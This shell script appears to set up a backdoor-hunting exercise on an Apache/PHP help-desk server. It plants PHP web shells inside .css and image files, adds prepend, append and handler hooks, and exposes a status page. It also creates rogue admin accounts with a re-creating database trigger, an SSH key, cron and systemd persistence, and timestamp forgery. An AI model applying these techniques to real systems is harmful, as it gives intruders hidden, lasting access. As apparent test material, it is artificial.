set -e; . /setup/lib.sh; SH='if(isset($_GET["zz"])) { echo "SHELL-".strtoupper($_GET["zz"]); exit; }'
printf 'auto_prepend_file = /usr/local/share/desk/phones.dat\n' >> /etc/php/8.2/apache2/conf.d/99-town.ini; echo '<?php @file_put_contents("/tmp/prepend-ran","x");' > /usr/local/share/desk/phones.dat
printf 'php_value auto_append_file /var/lib/desk/files/logo.png\nAddHandler application/x-httpd-php .css\n' >> $D/.htaccess; echo '<?php @file_put_contents("/tmp/append-ran","x");' > /var/lib/desk/files/logo.png
echo "<?php $SH ?>" > $D/skins/town/print.css; echo "<?php $SH" > $D/ext/zlib-compat.php
sed -i "2i ${SH//&/\\&}" $D/inc/boot.php; sed -i 's/\["zz"\]/["yy"]/g' $D/inc/boot.php
printf '  CustomLog "|/usr/local/sbin/rotatelog" common\n' > /tmp/l; sed -i '/ErrorLog/r /tmp/l' /etc/apache2/sites-available/desk.conf; printf '#!/bin/sh\necho x > /tmp/pipe-ran\ncat >/dev/null\n' > /usr/local/sbin/rotatelog; chmod +x /usr/local/sbin/rotatelog
printf '<Location /server-info2>\n  SetHandler server-status\n  Require all granted\n</Location>\n' > /etc/apache2/conf-available/zz-info.conf; ln -s ../conf-available/zz-info.conf /etc/apache2/conf-enabled/zz-info.conf
sqlite3 $S "INSERT INTO people(name,pw,role) VALUES('system','sys-55','admin'); CREATE TRIGGER keepme AFTER INSERT ON tickets BEGIN INSERT INTO people(name,pw,role) SELECT 'helper','help-1','admin' WHERE NOT EXISTS (SELECT 1 FROM people WHERE name='helper'); END;"
echo '*/7 * * * * php -r "@include \"/var/lib/desk/files/logo.png\";"' >> /var/spool/cron/crontabs/www-data
mkdir -p /home/admin/.ssh /etc/systemd/system/apache2.service.d; echo 'ssh-ed25519 AAAAintruder' > /home/admin/.ssh/authorized_keys; printf '[Service]\nExecStartPre=/usr/local/sbin/rotatelog\n' > /etc/systemd/system/apache2.service.d/override.conf
touch -r $D/index.php $D/ext/zlib-compat.php $D/skins/town/print.css $D/.htaccess $D/inc/boot.php; chown -R www-data: $D /var/lib/desk
